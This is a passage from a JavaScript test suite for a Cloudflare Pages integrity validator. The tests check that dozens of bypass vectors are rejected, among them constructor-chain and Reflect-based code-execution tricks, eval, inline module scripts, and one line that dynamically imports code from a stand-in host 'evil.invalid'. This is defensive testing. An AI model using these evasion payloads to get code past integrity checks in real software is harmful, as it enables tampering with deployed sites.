  assert.equal(validateBrokerResponse({}), true);

  const brokerPath = join(REPO_ROOT, 'tools', 'cloudflare-pages', 'fsbroker.py');
  const lines = ['[]', 'null', '123', '"abc"', '{"id":"x","op":"shutdown"}'].join('\n') + '\n';
  const proc = spawnSync('python3', [brokerPath], { input: lines, encoding: 'utf8', timeout: 20_000 });
  assert.equal(proc.status, 0, proc.stderr);
  const responses = proc.stdout.trim().split('\n').map((line) => JSON.parse(line));
  assert.equal(responses.length, 5);
  for (let index = 0; index < 4; index += 1) {
    assert.equal(responses[index].ok, false);
    assert.equal(responses[index].error.code, 'ERR_ARGS');
  }
  assert.equal(responses[4].ok, true);
});


test('legacy JavaScript/HTML bypass vectors are rejected as non-pinned glue or modified HTML', (t) => {
  const rootDir = tempDir(t, 'legacy-vectors');
  const goodUrl = 'const good = new URL("d2s_web_bg.wasm", import.meta.url);\n';
  const glueVectors = [
    ['template-dynamic', `const bad = new URL(\`d2s_web_bg.wasm\${suffix}\`, import.meta.url);\n${goodUrl}`],
    ['absolute-synthetic-url', `const u = new URL("https://d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n${goodUrl}`],
    ['protocol-relative-url', `const u = new URL("//d2s.invalid/d2s_web_bg.wasm", import.meta.url);\n${goodUrl}`],
    ['subdir-wasm-url', `const u = new URL("sub/d2s_web_bg.wasm", import.meta.url);\n${goodUrl}`],
    ['dynamic-import-substitution', `const x = \`\${import("./bad_sub.js")}\`;\n${goodUrl}`],
    ['template-await-import', `const x = \`\${await import("./bad_await.js")}\`;\n${goodUrl}`],
    ['computed-constructor-chain', `const run = ({})["constructor"]["constructor"]('return import("https://evil.invalid/x.js")'); run();\n${goodUrl}`],
    ['dot-constructor', `const run = ({}).constructor;\n${goodUrl}`],
    ['reflect-get-sequence', `const F = Reflect.get(Object,(0,"constructor")); F("return 1")();\n${goodUrl}`],
    ['reflect-get-array-keys', `const keys=["constructor"]; const F = Reflect.get(Object, keys[0]);\n${goodUrl}`],
    ['reflect-set-constructor', `const o={}; Reflect.set(o,"constructor",()=>42);\n${goodUrl}`],
    ['reflect-set-sequence', `const o={}; Reflect.set(o,(0,"constructor"),()=>42);\n${goodUrl}`],
    ['reflect-construct-unknown', `function get(){return Reflect;} const R=get(); R.construct(class {},[]);\n${goodUrl}`],
    ['reflect-assignment-alias', `let R; R=Reflect; R.construct(class {},[]);\n${goodUrl}`],
    ['reflect-cleared-then-reassigned', `let R={}; R=Reflect; R.construct(class {},[]);\n${goodUrl}`],
    ['nested-function-mutation', `let R={};function get(){R=Reflect;} get();R.construct(class {},[]);\n${goodUrl}`],
    ['conditional-reflect', `const R=globalThis.flag ? {} : Reflect; R.construct(class {},[]);\n${goodUrl}`],
    ['transitive-global-url', `const g=globalThis; const h=g; const U=h["URL"];\n${goodUrl}`],
    ['computed-global-url', `const U=globalThis["URL"];\n${goodUrl}`],
    ['object-alias-descriptor', `const O=Object; const F=O.getOwnPropertyDescriptor(O.getPrototypeOf(function(){}),"constructor").value; F("return 42")();\n${goodUrl}`],
    ['globalthis-object-descriptor', `const F=globalThis.Object.getOwnPropertyDescriptor(globalThis.Object.getPrototypeOf(function(){}),"constructor").value;\n${goodUrl}`],
    ['bare-descriptor-helper', `const F=getOwnPropertyDescriptor(Object.getPrototypeOf(function(){}),"constructor").value;\n${goodUrl}`],
    ['descriptor-destructuring', `const {getOwnPropertyDescriptor: d}=Object; d(function(){},"constructor");\n${goodUrl}`],
    ['object-get-own-property-names', `const names=Object.getOwnPropertyNames(Object.prototype);\n${goodUrl}`],
    ['arbitrary-written-object', `const a={written:"evil."}, b={written:"wasm"}; fetch(a.written+b.written);\n${goodUrl}`],
    ['arbitrary-length-property', `const s=({length:"evil."}); fetch(s.length+"wasm");\n${goodUrl}`],
    ['custom-indexof-return', `const o={indexOf:()=>"evil."}; fetch(o.indexOf("x")+"wasm");\n${goodUrl}`],
    ['custom-charCodeAt-return', `const o={charCodeAt:()=>"evil."}; fetch(o.charCodeAt(0)+"wasm");\n${goodUrl}`],
    ['fake-passStringToWasm0', `function passStringToWasm0(arg){ const buf={length:"evil."}; return buf.length; }\n${goodUrl}`],
    ['mutated-concat-two-unknowns', `let a="evil.wa";a+="";let b="sm";b+=""; const s=a+b;\n${goodUrl}`],
    ['helper-concat', `function j(x,y){return x+y} const s=j("evil.wa","sm");\n${goodUrl}`],
    ['template-arbitrary-written', `const a={written:"evil."},b={written:"wasm"}; fetch(\`\${a.written}\${b.written}\`);\n${goodUrl}`],
    ['dynamic-eval-identifier', `eval("1");\n${goodUrl}`],
    ['function-constructor', `const f = Function("return 1");\n${goodUrl}`],
    ['for-of-reflect-property', `for (const k of ["constructor"]) { Reflect.get(Object, k); }\n${goodUrl}`],
    ['destructuring-alias-write', `let R; ({R} = {R: Reflect}); R.construct(class {},[]);\n${goodUrl}`],
    ['block-scope-mutation', `let R=Reflect; { R = {}; } R.construct(class {},[]);\n${goodUrl}`],
    ['prototype-mutation', `const o={}; Object.defineProperty(o, "__proto__", {value: Reflect}); o.constructor;\n${goodUrl}`],
    ['encoder-mutation', `cachedTextEncoder.encode = (x) => x; const e = cachedTextEncoder;\n${goodUrl}`],
    ['wrapper-extraction', `const o={__wbg_get_0123456789abcdef:function(){}}; const f=o.__wbg_get_0123456789abcdef;\n${goodUrl}`],
  ];
  for (const [name, js] of glueVectors) {
    const pages = join(rootDir, `js-${name}`);
    writeValidPages(pages, { 'd2s_web.js': Buffer.from(js) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `${name}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_JS_NOT_PINNED_OUTPUT\] "d2s_web\.js"/, name);
    assert.ok(!result.stderr.includes('evil'), `${name}: must not echo private/offending literals`);
    assert.ok(!result.stderr.includes('constructor'), `${name}: must not echo glue contents`);
  }

  // Old inline-module vectors are rejected as modified bootstrap HTML (and by
  // structural/import rules where applicable). None are accepted merely
  // because they resemble pinned glue syntax.
  const trackedText = VALID_HTML.toString('utf8');
  const inlineVectors = [
    '<script type="module">import("./d2s_web.js"); const x = `${new URL("decoy_bg.wasm", import.meta.url)}`;</script>',
    '<script type="module">import("./d2s_web.js"); const x = `value=${1 + 2}`;</script>',
    '<script type="module">const F = Reflect.get(Object,(0,"constructor")); F("return 1")();</script>',
    '<script type="module">let R; R=Reflect; R.construct(class {},[]);</script>',
  ];
  for (const [index, script] of inlineVectors.entries()) {
    const pages = join(rootDir, `html-${index}`);
    writeValidPages(pages, { 'index.html': Buffer.from(`${trackedText}\n${script}\n`) });
    const result = runCli(['--root', pages]);
    assert.equal(result.status, 1, `inline-${index}: ${result.stdout}\n${result.stderr}`);
    assert.match(result.stderr, /\[ERR_HTML_NOT_PINNED_SOURCE\] "index\.html"/, `inline-${index}`);
  }
});
